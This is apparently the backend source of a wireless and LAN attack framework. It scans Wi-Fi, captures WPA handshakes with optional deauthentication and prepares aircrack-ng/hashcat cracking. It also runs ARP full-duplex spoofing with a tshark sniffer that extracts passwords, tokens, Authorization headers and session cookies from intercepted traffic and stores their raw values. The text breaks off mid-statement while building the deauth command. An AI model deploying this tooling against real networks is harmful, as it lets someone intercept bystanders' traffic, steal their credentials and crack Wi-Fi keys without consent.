#!/usr/bin/env python3
"""
Vortex Framework — Bettercap Independent Module Backend
=========================================================
Decoupled backend for two independent bettercap operations:

  Module A: WiFi WPA Capture & Cracking
    - wifi.recon via bettercap REST API or CLI
    - Handshake capture monitoring
    - Cracking worker (aircrack-ng / hashcat subprocess)

  Module B: ARP Full-Duplex Spoof & Live Sniffer
    - ARP spoof controls (targets, full-duplex toggle)
    - TShark-powered real-time packet stream via WebSocket
    - Protocol stats, credential detection, packet detail inspector

Each module has its own process pool so operations don't interfere.
"""

import os
import re
import json
import time
import signal
import subprocess
import threading
import shutil
import socket
import ipaddress
import xml.etree.ElementTree as ET
from pathlib import Path
from datetime import datetime
from urllib.parse import parse_qsl, urlsplit

from flask_socketio import SocketIO, emit

# Ensure sbin directories are always in PATH (even when launched as non-root or from venv)
for _sbin in ("/usr/local/sbin", "/usr/sbin", "/sbin"):
    if _sbin not in os.environ.get("PATH", "").split(os.pathsep):
        os.environ["PATH"] = f"{_sbin}{os.pathsep}{os.environ.get('PATH', '')}"

# ---------------------------------------------------------------------------
# Paths
# ---------------------------------------------------------------------------
BASE_DIR = Path(__file__).resolve().parent.parent
WORKSPACE_DIR = BASE_DIR / "workspace"
LOGS_DIR = WORKSPACE_DIR / "logs"
HS_DIR = WORKSPACE_DIR / "handshakes"
CAPTURES_DIR = WORKSPACE_DIR / "captures"

STRIP_ANSI = re.compile(r'\x1B\[[0-9;]*[mKHJG]')

# ---------------------------------------------------------------------------
# Credential detection keywords
# ---------------------------------------------------------------------------
SENSITIVE_KEYWORDS = [
    "password", "passwd", "passw", "pwd=", "pass=", "username=", "user=",
    "uid=", "email=", "authorization:", "authorization", "bearer ",
    "token=", "api_key", "apikey", "secret=", "login", "signin", "logon",
    "dologin", "oauth", "authenticate", "credential", "sessionid", "jsessionid", "phpsessid"
]

SENSITIVE_PARAM_NAMES = {
    "pass", "passwd", "password", "passw", "pwd", "secret", "token",
    "access_token", "auth", "api_key", "apikey", "key", "user", "username",
    "uid", "uname", "login", "email", "mail", "credential", "session",
    "sessionid", "jsessionid", "phpsessid", "sid",
}

DISPLAY_FILTER_PROTOCOLS = {
    "http", "https", "http2", "dns", "tls", "ssl", "dhcp", "bootp",
    "ftp", "telnet", "smtp", "imap", "pop", "ssh", "eapol", "wlan",
    "websocket", "kerberos", "ntlmssp", "smb", "smb2", "snmp", "sip",
}


def _classify_tshark_filter(expr: str) -> str:
    """Return 'display' (-Y) or 'bpf' (-f) so keywords like 'http' work on live capture."""
    raw = (expr or "").strip()
    if not raw:
        return "bpf"
    low = raw.lower()
    if low in DISPLAY_FILTER_PROTOCOLS:
        return "display"
    # Display-filter operators / dotted protocol fields (avoid matching IPv4 octets like 10.0.0.5)
    if any(tok in low for tok in ("==", "!=", ">=", "<=", "&&", "||", " contains ", " matches ")) or re.search(r"[a-z_]\.[a-z_]", low):
        return "display"
    # Expressions combining display-filter protocol names (e.g. "http or dns")
    tokens = re.findall(r"[a-z0-9_]+", low)
    if any(t in DISPLAY_FILTER_PROTOCOLS for t in tokens):
        return "display"
    return "bpf"


def _mask_value(val: str) -> str:
    s = str(val or "")
    if not s:
        return ""
    if len(s) <= 2:
        return "*" * len(s)
    if len(s) <= 4:
        return s[0] + ("•" * (len(s) - 1))
    return s[:2] + ("•" * min(8, len(s) - 3)) + s[-1]


def _decode_tshark_hex_bytes(raw_hex: str) -> str:
    cleaned = (raw_hex or "").replace(":", "").replace(" ", "").strip()
    if not cleaned:
        return ""
    try:
        data = bytes.fromhex(cleaned)
        text = data.decode("utf-8", errors="replace")
        return "".join(ch if (32 <= ord(ch) <= 126 or ch in "\r\n\t") else "." for ch in text)
    except Exception:
        return ""


def _analyze_http_exposure(proto, info, host, method, uri, content_type, auth_hdr, cookie_hdr, body_hex):
    """Extract structured HTTP metadata & exposed credential fields from TShark dissector columns."""
    p_up = (proto or "").upper()
    is_http = ("HTTP" in p_up and "TLS" not in p_up and "SSL" not in p_up) or bool(method or host or auth_hdr)
    body_text = _decode_tshark_hex_bytes(body_hex)
    exposed_fields = []
    seen = set()

    def add_field(name, value, location, always=False):
        k = (name or "").strip()
        if not k:
            return
        low_k = k.lower()
        is_sens = always or low_k in SENSITIVE_PARAM_NAMES or any(
            s in low_k for s in ("pass", "pwd", "secret", "token", "auth", "user", "uid", "login", "mail", "cred", "key")
        )
        if not is_sens:
            return
        sig = (location, low_k)
        if sig in seen:
            return
        seen.add(sig)
        v_clean = str(value or "").strip()[:180]
        exposed_fields.append({
            "name": k,
            "location": location,
            "masked": _mask_value(v_clean),
            "value": v_clean,
        })

    # 1. URL query parameters
    if uri and "?" in uri:
        try:
            for k, v in parse_qsl(urlsplit(uri).query, keep_blank_values=True):
                add_field(k, v, "query")
        except Exception:
            pass

    # 2. HTTP form-urlencoded body
    ct_low = (content_type or "").lower()
    if body_text and ("form-urlencoded" in ct_low or ("=" in body_text and "&" in body_text) or "=" in body_text):
        try:
            for k, v in parse_qsl(body_text.strip(), keep_blank_values=True):
                if len(k) <= 64 and "\n" not in k:
                    add_field(k, v, "body")
        except Exception:
            pass

    # 3. Authorization header
    if auth_hdr:
        add_field("Authorization", auth_hdr, "header", always=True)

    # 4. Cookies (only flag session/auth-like cookies)
    if cookie_hdr:
        for pair in cookie_hdr.split(";"):
            if "=" in pair:
                ck, cv = pair.split("=", 1)
                add_field(ck.strip(), cv.strip(), "cookie")

    # Build masked body preview
    body_masked = body_text[:600]
    for f in exposed_fields:
        if f["location"] == "body" and f["value"]:
            body_masked = body_masked.replace(f["value"], f["masked"])

    # Determine whether this packet represents an exposed auth / credential event
    hay = f"{info} {uri} {auth_hdr} {body_text}".lower()
    matched_kw = None
    for kw in SENSITIVE_KEYWORDS:
        if kw in hay:
            matched_kw = kw
            break
    is_cred = bool(exposed_fields or matched_kw)

    http_details = None
    if is_http or body_text or uri:
        http_details = {
            "host": (host or "").strip(),
            "method": (method or "").strip(),
            "uri": (uri or "").strip(),
            "content_type": (content_type or "").strip(),
            "authorization_masked": _mask_value(auth_hdr) if auth_hdr else "",
            "authorization_raw": (auth_hdr or "").strip()[:240],
            "cookie_present": bool(cookie_hdr),
            "cookie_masked": "; ".join(
                f"{p.split('=',1)[0].strip()}={_mask_value(p.split('=',1)[1].strip())}" if "=" in p else p.strip()
                for p in (cookie_hdr or "").split(";") if p.strip()
            )[:320],
            "cookie_raw": (cookie_hdr or "").strip()[:320],
            "body_preview_masked": body_masked,
            "body_preview_raw": body_text[:600],
            "cleartext": True,
            "matched_keyword": matched_kw,
        }

    return is_cred, exposed_fields, http_details, matched_kw


def _sudo_prefix():
    """Return 'sudo -n ' when non-root so subprocesses never block on TTY prompts."""
    return "" if os.geteuid() == 0 else "sudo -n "


def _has_root_privileges():
    """Return True if running as root or passwordless sudo is available."""
    if os.geteuid() == 0:
        return True
    try:
        res = subprocess.run(["sudo", "-n", "true"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=2)
        return res.returncode == 0
    except Exception:
        return False


def _restore_managed_iface(iface):
    """Stop monitor mode (both <iface>mon and <iface>), restore managed mode, and restart NetworkManager."""
    sudo_pfx = _sudo_prefix()
    target = (iface or "").strip()
    target_block = ""
    if target:
        target_block = (
            f"airmon-ng stop {target}mon 2>/dev/null || true; "
            f"airmon-ng stop {target} 2>/dev/null || true; "
            f"ip link set {target} down 2>/dev/null || true; "
            f"iw dev {target} set type managed 2>/dev/null || true; "
            f"ip link set {target} up 2>/dev/null || true; "
        )
    subprocess.run(
        f"{sudo_pfx}bash -c '"
        "for m in $(iw dev 2>/dev/null | awk \"$1==\\\"Interface\\\" && $2~/mon/{print $2}\"); do "
        "  airmon-ng stop \"$m\" 2>/dev/null || true; "
        "done; "
        "for w in $(iw dev 2>/dev/null | awk \"$1==\\\"Interface\\\"{i=$2} $1==\\\"type\\\" && $2==\\\"monitor\\\"{print i}\"); do "
        "  airmon-ng stop \"$w\" 2>/dev/null || true; "
        "  ip link set \"$w\" down 2>/dev/null || true; "
        "  iw dev \"$w\" set type managed 2>/dev/null || true; "
        "  ip link set \"$w\" up 2>/dev/null || true; "
        "done; "
        f"{target_block}"
        "systemctl restart NetworkManager 2>/dev/null || true'",
        shell=True, capture_output=True
    )


def clean(text):
    return STRIP_ANSI.sub('', text)


# ==========================================================================
# Module State — independent from the main pipeline
# ==========================================================================
bettercap_state = {
    # --- WiFi Module ---
    "wifi": {
        "running": False,
        "recon_active": False,
        "interface": None,
        "access_points": [],
        "handshakes": [],
        "capture_status": "idle",  # idle | listening | captured
        "crack_status": "idle",    # idle | running | found | exhausted
        "crack_result": None,
        "process": None,           # bettercap wifi process
        "crack_process": None,     # aircrack/hashcat process
    },
    # --- ARP / Sniffer Module ---
    "arp": {
        "running": False,
        "interface": None,
        "fullduplex": True,
        "targets": "",             # comma-separated target IPs
        "gateway": "",
        "spoof_active": False,
        "sniffer_active": False,
        "process": None,           # bettercap ARP process
        "tshark_process": None,    # tshark live stream process
        "packet_count": 0,
        "proto_stats": {
            "DNS": 0, "HTTP": 0, "TLS": 0, "ARP": 0,
            "TCP": 0, "UDP": 0, "ICMP": 0, "DHCP": 0, "OTHER": 0
        },
        "credentials": [],
        "hosts": [],               # discovered network hosts
        "active_pcap_file": "",    # current replay or live session PCAP path for deep inspection
        "ip_host_map": {},         # cached IP -> hostname (from DNS, SNI, TLS cert, HTTP Host, PTR)
    },
}


def _is_public_ipv4_or_v6(ip_str: str) -> bool:
    """Return True if ip_str is a globally routable IP (safe/worthwhile for PTR lookup)."""
    try:
        addr = ipaddress.ip_address((ip_str or "").strip())
        return not (addr.is_private or addr.is_loopback or addr.is_multicast or addr.is_link_local or addr.is_reserved or addr.is_unspecified)
    except ValueError:
        return False


def _clean_cert_or_ptr_host(raw_host: str) -> str:
    """Normalize certificate SAN / PTR hostname into a concise readable domain."""
    h = (raw_host or "").strip().rstrip(".").lower()
    if not h:
        return ""
    if h.startswith("*."):
        h = h[2:]
    # Shorten common verbose reverse-DNS labels slightly while keeping full domain identity
    return h[:200]


def _parse_tshark_hex_dump(hex_text: str) -> bytes:
    """Convert `tshark -x` output into raw frame bytes."""
    raw = bytearray()
    for line in (hex_text or "").splitlines():
        # Typical line: "0000  80 00 00 00 ff ff ...   ...ascii..."
        m = re.match(r"^[0-9a-fA-F]{4,}\s+((?:[0-9a-fA-F]{2}\s+)+)", line)
        if not m:
            continue
        for tok in m.group(1).split():
            if len(tok) == 2:
                try:
                    raw.append(int(tok, 16))
                except ValueError:
                    pass
    return bytes(raw)


def _extract_ascii_strings(data: bytes, min_len: int = 4, limit: int = 500):
    """Extract printable ASCII strings with byte offsets for quick readability."""
    results = []
    start = None
    buf = bytearray()
    for i, b in enumerate(data):
        if 32 <= b <= 126:
            if start is None:
                start = i
            buf.append(b)
        else:
            if start is not None and len(buf) >= min_len:
                results.append({"offset": start, "length": len(buf), "text": buf.decode("ascii", errors="ignore")[:2048]})
                if len(results) >= limit:
                    return results
            start = None
            buf.clear()
    if start is not None and len(buf) >= min_len and len(results) < limit:
        results.append({"offset": start, "length": len(buf), "text": buf.decode("ascii", errors="ignore")[:2048]})
    return results


def _pdml_elem_to_node(elem, depth: int = 0, counter=None):
    """Convert a TShark PDML <proto>/<field> XML element into a compact JSON tree."""
    if counter is None:
        counter = [0]
    if depth > 10 or counter[0] > 2000:
        return None
    if elem.attrib.get("hide") == "yes":
        return None
    name = elem.attrib.get("name", "")
    if name == "geninfo":
        return None
    showname = elem.attrib.get("showname") or elem.attrib.get("show") or name
    try:
        pos = int(elem.attrib.get("pos", "0") or 0)
    except ValueError:
        pos = 0
    try:
        size = int(elem.attrib.get("size", "0") or 0)
    except ValueError:
        size = 0
    counter[0] += 1
    children = []
    for child in list(elem):
        node = _pdml_elem_to_node(child, depth + 1, counter)
        if node:
            children.append(node)
    return {
        "name": name,
        "label": showname,
        "show": elem.attrib.get("show", ""),
        "value": elem.attrib.get("value", ""),
        "pos": pos,
        "size": size,
        "children": children,
    }


def inspect_packet_contents(frame_num: int, source_path: str = ""):
    """Deep-inspect a single frame from a workspace PCAP/CAP file via TShark PDML + hex dump."""
    tshark_bin = shutil.which("tshark")
    if not tshark_bin:
        return {"error": "TShark not installed on host"}, 503

    candidate = (source_path or bettercap_state["arp"].get("active_pcap_file") or "").strip()
    if not candidate:
        return {"error": "No active capture file available for deep inspection"}, 404

    try:
        resolved = Path(candidate).resolve()
        workspace_root = WORKSPACE_DIR.resolve()
        allowed_tmp = Path("/tmp/vortex_live_session.pcap").resolve()
        if not resolved.is_relative_to(workspace_root) and resolved != allowed_tmp:
            return {"error": "Source path outside workspace is not allowed"}, 403
        if not resolved.is_file():
            return {"error": f"Capture file not found: {resolved.name}"}, 404
    except Exception as exc:
        return {"error": f"Invalid source path: {exc}"}, 400

    flt = f"frame.number == {int(frame_num)}"
    try:
        pdml_proc = subprocess.run(
            [tshark_bin, "-r", str(resolved), "-Y", flt, "-T", "pdml"],
            capture_output=True, text=True, timeout=20,
        )
        hex_proc = subprocess.run(
            [tshark_bin, "-r", str(resolved), "-Y", flt, "-x"],
            capture_output=True, text=True, timeout=20,
        )
    except subprocess.TimeoutExpired:
        return {"error": "TShark inspection timed out"}, 504
    except Exception as exc:
        return {"error": f"TShark failed: {exc}"}, 500

    raw_bytes = _parse_tshark_hex_dump(hex_proc.stdout or "")
    layers = []
    if (pdml_proc.stdout or "").strip():
        try:
            root = ET.fromstring(pdml_proc.stdout)
            pkt_el = root.find("packet")
            if pkt_el is not None:
                counter = [0]
                for proto_el in pkt_el.findall("proto"):
                    node = _pdml_elem_to_node(proto_el, 0, counter)
                    if node:
                        layers.append(node)
        except ET.ParseError:
            pass

    if not layers and not raw_bytes:
        return {"error": f"Frame #{frame_num} not found in {resolved.name}"}, 404

    return {
        "frame_num": int(frame_num),
        "source": str(resolved),
        "source_name": resolved.name,
        "length": len(raw_bytes),
        "raw_hex": raw_bytes.hex(),
        "layers": layers,
        "strings": _extract_ascii_strings(raw_bytes),
        "utf8_preview": "".join(ch if (32 <= ord(ch) <= 126 or ch in "\r\n\t") else "." for ch in raw_bytes.decode("utf-8", errors="replace"))[:65536],
    }, 200


def peek_capture_summary(source_path: str):
    """Return lightweight capture overview (frame count, protocols, SSIDs) for a workspace file."""
    tshark_bin = shutil.which("tshark")
    if not tshark_bin:
        return {"error": "TShark not installed on host"}, 503
    try:
        resolved = Path((source_path or "").strip()).resolve()
        if not resolved.is_relative_to(WORKSPACE_DIR.resolve()) or not resolved.is_file():
            return {"error": "Capture file not found inside workspace"}, 404
    except Exception as exc:
        return {"error": f"Invalid source path: {exc}"}, 400

    sample_limit = 50000
    try:
        res = subprocess.run(
            [
                tshark_bin, "-r", str(resolved), "-c", str(sample_limit),
                "-T", "fields", "-e", "_ws.col.Protocol", "-e", "_ws.col.Time", "-e", "wlan.ssid",
            ],
            capture_output=True, text=True, timeout=25,
        )
    except subprocess.TimeoutExpired:
        return {"error": "Capture peek timed out"}, 504
    except Exception as exc:
        return {"error": f"TShark peek failed: {exc}"}, 500

    proto_counts = {}
    ssids = []
    seen_ssids = set()
    first_t = None
    last_t = None
    total = 0
    for line in (res.stdout or "").splitlines():
        parts = line.split("\t")
        if not parts:
            continue
        total += 1
        p = (parts[0] or "OTHER").strip() or "OTHER"
        proto_counts[p] = proto_counts.get(p, 0) + 1
        if len(parts) > 1 and parts[1].strip():
            try:
                tv = float(parts[1].strip())
                if first_t is None:
                    first_t = tv
                last_t = tv
            except ValueError:
                pass
        if len(parts) > 2 and parts[2].strip():
            s = _decode_tshark_hex_bytes(parts[2].strip()).strip()
            if s and s not in seen_ssids and len(ssids) < 50:
                seen_ssids.add(s)
                ssids.append(s)

    top_protos = sorted(proto_counts.items(), key=lambda kv: kv[1], reverse=True)[:12]
    duration = round((last_t - first_t), 2) if (first_t is not None and last_t is not None) else 0.0
    return {
        "source": str(resolved),
        "source_name": resolved.name,
        "sampled_frames": total,
        "capped": total >= sample_limit,
        "duration_sec": duration,
        "size_bytes": resolved.stat().st_size,
        "protocols": [{"name": k, "count": v} for k, v in top_protos],
        "ssids": ssids,
    }, 200


def _kill_proc(proc):
    """Safely terminate a subprocess (sending SIGINT first for clean ARP restore)."""
    if proc and proc.poll() is None:
        try:
            proc.send_signal(signal.SIGINT)
            proc.wait(timeout=3)
        except Exception:
            try:
                proc.terminate()
                proc.wait(timeout=2)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass


def _stream_to_socket(proc, event_name, socketio, extra=None):
    """Read subprocess stdout line-by-line and emit via socketio."""
    try:
        for line in iter(proc.stdout.readline, ''):
            if not line:
                break
            payload = {
                "line": line.rstrip('\n'),
                "clean": clean(line.rstrip('\n')),
                "timestamp": datetime.now().strftime("%H:%M:%S.%f")[:-3],
            }
            if extra:
                payload.update(extra)
            socketio.emit(event_name, payload)
        proc.wait()
        socketio.emit(event_name + "_complete", {
            "exit_code": proc.returncode,
        })
    except Exception as e:
        socketio.emit(event_name, {
            "line": f"[error] {e}",
            "clean": f"[error] {e}",
            "timestamp": datetime.now().strftime("%H:%M:%S"),
        })


def _emit_error(socketio, module, message, detail=""):
    """Emit a structured error toast and log to module terminal."""
    socketio.emit("bc_error", {
        "module": module,
        "message": message,
        "detail": str(detail) if detail else "",
        "timestamp": datetime.now().strftime("%H:%M:%S"),
    })
    socketio.emit("bc_terminal", {
        "module": module,
        "line": f"[-] ERROR: {message}" + (f" — {detail}" if detail else ""),
        "clean": f"[-] ERROR: {message}" + (f" — {detail}" if detail else ""),
    })


def _emit_success(socketio, module, message):
    """Emit a structured success toast and log to module terminal."""
    socketio.emit("bc_success", {
        "module": module,
        "message": message,
        "timestamp": datetime.now().strftime("%H:%M:%S"),
    })
    socketio.emit("bc_terminal", {
        "module": module,
        "line": f"[+] {message}",
        "clean": f"[+] {message}",
    })


# ==========================================================================
# Register all socket events for the bettercap modules
# ==========================================================================
def register_bettercap_events(socketio: SocketIO):
    """Attach all bettercap module socket handlers."""

    # ------------------------------------------------------------------
    # Shared: System Capability & Tool Health Check
    # ------------------------------------------------------------------
    @socketio.on("bc_check_system")
    def bc_check_system():
        """Audit required CLI tools on the host system."""
        tools = {
            "bettercap": bool(shutil.which("bettercap")),
            "tshark": bool(shutil.which("tshark")),
            "wifite": bool(shutil.which("wifite")),
            "airmon_ng": bool(shutil.which("airmon-ng")),
            "aircrack_ng": bool(shutil.which("aircrack-ng")),
            "hashcat": bool(shutil.which("hashcat")),
            "hcxpcapngtool": bool(shutil.which("hcxpcapngtool")),
            "arp_scan": bool(shutil.which("arp-scan")),
            "nmcli": bool(shutil.which("nmcli")),
            "iw": bool(shutil.which("iw")),
        }
        has_root = os.geteuid() == 0
        can_sudo = False
        if has_root:
            can_sudo = True
        else:
            try:
                res = subprocess.run("sudo -n true 2>/dev/null", shell=True, timeout=2)
                can_sudo = (res.returncode == 0)
            except Exception:
                can_sudo = False

        emit("bc_system_status", {
            "tools": tools,
            "is_root": has_root,
            "can_sudo": can_sudo,
            "timestamp": datetime.now().strftime("%H:%M:%S"),
        })

    # ------------------------------------------------------------------
    # Shared: Get module state
    # ------------------------------------------------------------------
    @socketio.on("bc_get_state")
    def bc_get_state():
        safe_wifi = {k: v for k, v in bettercap_state["wifi"].items()
                     if k not in ("process", "crack_process")}
        safe_arp = {k: v for k, v in bettercap_state["arp"].items()
                    if k not in ("process", "tshark_process")}
        emit("bc_state_update", {"wifi": safe_wifi, "arp": safe_arp})

    # ------------------------------------------------------------------
    # Shared: Detect available interfaces for the bettercap modules
    # ------------------------------------------------------------------
    @socketio.on("bc_detect_interfaces")
    def bc_detect_interfaces():
        interfaces = []
        try:
            all_ifaces = set()
            result = subprocess.run(
                "ip -o link show 2>/dev/null | awk -F': ' '{print $2}'",
                shell=True, capture_output=True, text=True, timeout=5
            )
            for item in result.stdout.strip().split('\n'):
                clean_name = item.strip().split('@')[0]
                if clean_name and clean_name != "lo":
                    all_ifaces.add(clean_name)

            sys_net = Path("/sys/class/net")
            if sys_net.exists():
                for entry in sys_net.iterdir():
                    if entry.name != "lo":
                        all_ifaces.add(entry.name)

            for iface in sorted(all_ifaces):
                iface_type = "ethernet"
                if (Path(f"/sys/class/net/{iface}/wireless").exists()
                        or Path(f"/sys/class/net/{iface}/phy80211").exists()):
                    iface_type = "wireless"
                else:
                    wireless_check = subprocess.run(
                        f"iw dev {iface} info 2>/dev/null",
                        shell=True, capture_output=True, text=True, timeout=3
                    )
                    if wireless_check.returncode == 0:
                        iface_type = "wireless"

                ip_check = subprocess.run(
                    f"ip -4 addr show dev {iface} 2>/dev/null | awk '/inet /{{print $2}}' | cut -d/ -f1 | head -n 1",
                    shell=True, capture_output=True, text=True, timeout=3
                )
                ip_addr = ip_check.stdout.strip() or None

                mac_addr = None
                mac_file = Path(f"/sys/class/net/{iface}/address")
                if mac_file.exists():
                    mac_addr = mac_file.read_text(errors="ignore").strip() or None

                interfaces.append({
                    "name": iface,
                    "type": iface_type,
                    "ip": ip_addr,
                    "mac": mac_addr,
                })
        except Exception as e:
            emit("bc_terminal", {
                "module": "system",
                "line": f"[-] Interface detection error: {e}",
                "clean": f"[-] Interface detection error: {e}",
            })

        emit("bc_interfaces", {"interfaces": interfaces})

    # ------------------------------------------------------------------
    # Shared: Discover gateway
    # ------------------------------------------------------------------
    @socketio.on("bc_detect_gateway")
    def bc_detect_gateway():
        try:
            gw_result = subprocess.run(
                "ip route | awk '/default/ {print $3}' | head -1",
                shell=True, capture_output=True, text=True, timeout=5
            )
            gateway = gw_result.stdout.strip()
            emit("bc_gateway_detected", {"gateway": gateway})
        except Exception:
            emit("bc_gateway_detected", {"gateway": ""})

    # ------------------------------------------------------------------
    # Shared: Discover hosts on the network
    # ------------------------------------------------------------------
    @socketio.on("bc_discover_hosts")
    def bc_discover_hosts(data):
        iface = data.get("interface", "")
        if not iface:
            _emit_error(socketio, "arp", "No interface selected", "Please select a network interface before discovering hosts.")
            emit("bc_hosts_discovered", {"hosts": []})
            return

        emit("bc_terminal", {
            "module": "arp",
            "line": f"[*] Discovering hosts on {iface}...",
            "clean": f"[*] Discovering hosts on {iface}...",
        })

        hosts = []
        sudo_pfx = _sudo_prefix()
        try:
            # Use arp-scan first when available
            if shutil.which("arp-scan"):
                result = subprocess.run(
                    f"{sudo_pfx}arp-scan -I {iface} --localnet 2>/dev/null",
                    shell=True, capture_output=True, text=True, timeout=15
                )
                for line in result.stdout.strip().split('\n'):
                    parts = line.split('\t')
                    if len(parts) >= 3 and re.match(r'\d+\.\d+\.\d+\.\d+', parts[0].strip()):
                        hosts.append({
                            "ip": parts[0].strip(),
                            "mac": parts[1].strip(),
                            "vendor": parts[2].strip() if len(parts) > 2 else "Unknown",
                        })

            # Fallback to kernel neighbor table if arp-scan unavailable or yielded no rows
            if not hosts:
                result = subprocess.run(
                    f"ip neigh show dev {iface} 2>/dev/null | awk '{{print $1, $5, $4}}'",
                    shell=True, capture_output=True, text=True, timeout=10
                )
                for line in result.stdout.strip().split('\n'):
                    parts = line.split()
                    if len(parts) >= 2 and re.match(r'\d+\.\d+\.\d+\.\d+', parts[0]):
                        mac_val = parts[1] if ":" in parts[1] else "Unknown"
                        hosts.append({
                            "ip": parts[0],
                            "mac": mac_val,
                            "vendor": parts[2] if len(parts) > 2 else "Neighbor Cache",
                        })
        except Exception as e:
            emit("bc_terminal", {
                "module": "arp",
                "line": f"[-] Host discovery error: {e}",
                "clean": f"[-] Host discovery error: {e}",
            })

        bettercap_state["arp"]["hosts"] = hosts
        emit("bc_hosts_discovered", {"hosts": hosts})
        emit("bc_terminal", {
            "module": "arp",
            "line": f"[+] Found {len(hosts)} host(s) on the network",
            "clean": f"[+] Found {len(hosts)} host(s) on the network",
        })

    # ===================================================================
    # MODULE A: WiFi WPA Capture & Cracking
    # ===================================================================

    @socketio.on("bc_wifi_scan")
    def bc_wifi_scan(data):
        """Scan for WiFi access points using iw / nmcli."""
        iface = data.get("interface", "")
        if not iface:
            _emit_error(socketio, "wifi", "No interface selected", "Please select a wireless network interface before scanning.")
            emit("bc_wifi_aps", {"access_points": []})
            return

        bettercap_state["wifi"]["interface"] = iface
        bettercap_state["wifi"]["recon_active"] = True

        emit("bc_terminal", {
            "module": "wifi",
            "line": f"[*] Scanning for access points on {iface}...",
            "clean": f"[*] Scanning for access points on {iface}...",
        })

        aps = []
        try:
            subprocess.run(
                f"nmcli dev wifi rescan ifname {iface} 2>/dev/null",
                shell=True, capture_output=True, timeout=8
            )
            time.sleep(2)
            result = subprocess.run(
                f"nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY dev wifi list ifname {iface}",
                shell=True, capture_output=True, text=True, timeout=10
            )
            for line in result.stdout.strip().split('\n'):
                if not line:
                    continue
                # Parse nmcli -t output (colon-delimited, but BSSID has colons)
                mac_match = re.search(r'([0-9A-Fa-f]{2}\\?:){5}[0-9A-Fa-f]{2}', line)
                if mac_match:
                    raw_bssid = mac_match.group(0)
                    bssid = raw_bssid.replace('\\', '')
                    idx = line.index(raw_bssid)
                    ssid = line[:idx].rstrip(':').replace('\\:', ':') or "<hidden>"
                    rest = line[idx + len(raw_bssid):].lstrip(':')
                    rest_parts = rest.split(':')
                    aps.append({
                        "ssid": ssid,
                        "bssid": bssid,
                        "channel": rest_parts[0] if len(rest_parts) > 0 else "?",
                        "signal": rest_parts[1] if len(rest_parts) > 1 else "?",
                        "security": ':'.join(rest_parts[2:]) if len(rest_parts) > 2 else "OPN",
                        "clients": 0,
                    })
                else:
                    parts = line.split(':')
                    if len(parts) >= 5:
                        aps.append({
                            "ssid": parts[0] or "<hidden>",
                            "bssid": ':'.join(parts[1:7]),
                            "channel": parts[7] if len(parts) > 7 else "?",
                            "signal": parts[8] if len(parts) > 8 else "?",
                            "security": ':'.join(parts[9:]) if len(parts) > 9 else "OPN",
                            "clients": 0,
                        })

            # Fallback to `iw dev <iface> scan` if nmcli yielded no APs (e.g. NetworkManager stopped)
            if not aps and shutil.which("iw") and _has_root_privileges():
                sudo_pfx = _sudo_prefix()
                iw_scan = subprocess.run(
                    f"{sudo_pfx}iw dev {iface} scan 2>/dev/null",
                    shell=True, capture_output=True, text=True, timeout=15
                )
                cur = None
                for raw_l in iw_scan.stdout.splitlines():
                    m_bss = re.match(r'^BSS\s+([0-9a-fA-F:]{17})', raw_l)
                    if m_bss:
                        if cur:
                            aps.append(cur)
                        cur = {
                            "ssid": "<hidden>",
                            "bssid": m_bss.group(1).upper(),
                            "channel": "?",
                            "signal": "-70",
                            "security": "OPN",
                            "clients": 0,
                        }
                    elif cur:
                        s_line = raw_l.strip()
                        if s_line.startswith("SSID:"):
                            cur["ssid"] = s_line[5:].strip() or "<hidden>"
                        elif s_line.startswith("signal:"):
                            m_sig = re.search(r'(-?\d+(?:\.\d+)?)', s_line)
                            if m_sig:
                                cur["signal"] = str(int(float(m_sig.group(1))))
                        elif "DS Parameter set: channel" in s_line:
                            cur["channel"] = s_line.split()[-1]
                        elif s_line.startswith("RSN:"):
                            cur["security"] = "WPA2"
                        elif s_line.startswith("WPA:") and cur["security"] == "OPN":
                            cur["security"] = "WPA"
                if cur:
                    aps.append(cur)
        except Exception as e:
            emit("bc_terminal", {
                "module": "wifi",
                "line": f"[-] WiFi scan error: {e}",
                "clean": f"[-] WiFi scan error: {e}",
            })

        bettercap_state["wifi"]["access_points"] = aps
        bettercap_state["wifi"]["recon_active"] = False
        emit("bc_wifi_aps", {"access_points": aps})
        emit("bc_terminal", {
            "module": "wifi",
            "line": f"[+] Found {len(aps)} access point(s)",
            "clean": f"[+] Found {len(aps)} access point(s)",
        })

    @socketio.on("bc_wifi_capture")
    def bc_wifi_capture(data):
        """Start WPA handshake capture for a target BSSID."""
        iface = data.get("interface", "")
        bssid = data.get("bssid", "")
        channel = data.get("channel", "")
        ssid = data.get("ssid", "")
        deauth = data.get("deauth", True)
        try:
            duration = int(data.get("duration", 0) or 0)
        except (TypeError, ValueError):
            duration = 0

        if not iface or not bssid:
            _emit_error(socketio, "wifi", "Target selection required", "Please select a target access point with valid BSSID and interface.")
            emit("bc_wifi_capture_status", {"status": "idle"})
            return

        if not shutil.which("airodump-ng") or not shutil.which("airmon-ng"):
            _emit_error(socketio, "wifi", "aircrack-ng suite missing", "airodump-ng / airmon-ng is required for handshake capture. Install: sudo apt install aircrack-ng")
            emit("bc_wifi_capture_status", {"status": "idle"})
            return

        if not _has_root_privileges():
            _emit_error(socketio, "wifi", "Root privileges required", "Launch Web Dashboard via './vortex_web.sh start' or './vortex.sh web' for one-time root grant.")
            emit("bc_wifi_capture_status", {"status": "idle"})
            return

        _kill_proc(bettercap_state["wifi"]["process"])

        bettercap_state["wifi"]["running"] = True
        bettercap_state["wifi"]["capture_status"] = "listening"
        bettercap_state["wifi"]["interface"] = iface

        os.makedirs(str(HS_DIR), exist_ok=True)
        os.makedirs(str(CAPTURES_DIR), exist_ok=True)

        emit("bc_wifi_capture_status", {"status": "listening", "bssid": bssid, "ssid": ssid})

        # Build capture command — use airodump-ng for handshake capture
        capture_file = str(CAPTURES_DIR / f"capture_{bssid.replace(':', '')}")
        sudo_pfx = _sudo_prefix()
        cmd = (
            f"{sudo_pfx}bash -c '"
            f"airmon-ng check kill 2>/dev/null; "
            f"sleep 1; "
            f"airmon-ng start {iface} 2>&1; "
            f"MON_IF=$(iw dev 2>/dev/null | awk \"\\$1==\\\"Interface\\\" && \\$2~/mon/{{print \\$2}}\" | head -1); "
            f"if [ -z \"$MON_IF\" ]; then MON_IF=\"{iface}mon\"; fi; "
            f"echo \"MONITOR_IFACE=$MON_IF\"; "
        )

        if deauth:
            # Run deauth in background alongside capture (cleaned up when capture exits)
            cmd += (
